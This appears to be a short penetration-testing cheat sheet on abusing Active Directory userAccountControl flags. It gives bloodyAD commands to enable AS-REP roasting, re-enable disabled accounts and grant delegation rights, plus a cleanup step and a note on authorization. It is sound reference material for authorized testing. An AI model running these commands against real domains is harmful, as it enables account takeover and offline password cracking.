# UAC Abuse

Back to [Privileges and Groups](README.md) | Related: [BloodyAD](../ad/bloodyad.md)

`userAccountControl` flags change account behavior. Only modify an account when you have the required permission and authorization.

## Enable AS-REP Roasting

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add uac '<TARGET_USER>' -f DONT_REQ_PREAUTH
```

## Enable a Disabled Account

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  remove uac '<TARGET_USER>' -f ACCOUNTDISABLE
```

## Add Trusted for Delegation

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  add uac '<TARGET_USER>' -f TRUSTED_TO_AUTH_FOR_DELEGATION
```

## Restore the Flag

Record the original value before changing it, then remove or restore the flag during cleanup.

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get object '<TARGET_USER>' --attr userAccountControl
```
